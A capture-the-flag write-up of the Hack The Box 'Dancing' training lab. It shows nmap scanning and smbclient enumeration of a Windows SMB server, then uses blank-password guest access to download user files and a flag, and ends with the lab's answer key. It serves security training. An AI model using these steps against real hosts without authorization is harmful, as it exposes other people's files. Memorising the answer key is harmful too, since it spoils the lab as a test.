# HTB Starting Point — Dancing

**Difficulty:** Very Easy | **OS:** Windows | **XP:** 150

Target IP (example from session): `10.129.1.12`

```bash
export ip=10.129.1.12
```

---

## 1. Nmap Scan

```bash
sudo nmap $ip
```

### Results

| Port | State | Service |
|------|-------|---------|
| 135/tcp | open | msrpc |
| 139/tcp | open | netbios-ssn |
| 445/tcp | open | microsoft-ds |
| 5985/tcp | open | wsman |

- **SMB** = **Server Message Block** — a protocol for shared access to files, printers, and serial ports between nodes on a network.
- SMB primarily operates over **port 445** (modern/direct-TCP SMB); historically also via 139 (NetBIOS session service).
- Port 445's Nmap service name: **microsoft-ds**

---

## 2. SMB Share Enumeration

### List available shares

```bash
smbclient -L //$ip
```

- `-L` — the switch used to **list** available SMB shares on a host.
- Prompted for a password (just press Enter / leave blank for a null/guest session).

### Results

```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
WorkShares      Disk
```

- Total shares listed: **4** (`ADMIN$`, `C$`, `IPC$`, `WorkShares`)
- `ADMIN$`, `C$`, and `IPC$` are default administrative/hidden shares.
- **`WorkShares`** is the custom, non-default share — and the one accessible with a blank password.

---

## 3. Accessing the WorkShares Share

```bash
smbclient //$ip/WorkShares
```
(blank password when prompted)

### Directory listing
```
smb: \> ls
  Amy.J      D
  James.P    D
```

### Exploring Amy.J

```
smb: \> cd Amy.J
smb: \Amy.J\> ls
  worknotes.txt   A   94 bytes

smb: \Amy.J\> get worknotes.txt
```
Downloads `worknotes.txt` (94 bytes) to the local machine.

### Exploring James.P

```
smb: \> cd James.P
smb: \James.P\> ls
  flag.txt   A   32 bytes

smb: \James.P\> get flag.txt
```
Downloads `flag.txt` (32 bytes) to the local machine.

> **Command to download files within the SMB shell:** `get`

```
smb: \James.P\> exit
```

---

## 4. Retrieving the Flag

```bash
cat flag.txt
```

Flag found on the SMB share (32-character hex string, format typical of HTB Starting Point flags).

---

## Summary of Task Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | SMB acronym | Server Message Block |
| 2 | Port SMB operates on | 445 |
| 3 | Service name for port 445 in Nmap | `microsoft-ds` |
| 4 | smbclient switch to list shares | `-L` |
| 5 | Number of shares on Dancing | 4 |
| 6 | Share accessible with blank password | `WorkShares` |
| 7 | Command to download files in SMB shell | `get` |

---

## Tools Used
- `nmap` — port/service scanning
- `smbclient` — SMB share enumeration and file retrieval

## Key Takeaways
- SMB shares can sometimes be accessed with null/blank credentials, exposing files not intended for public access.
- Enumerating user-named subdirectories (`Amy.J`, `James.P`) on an open share can reveal sensitive files like notes and flags.
- Default administrative shares (`ADMIN$`, `C$`, `IPC$`) exist by default on Windows SMB but usually require valid credentials to access.
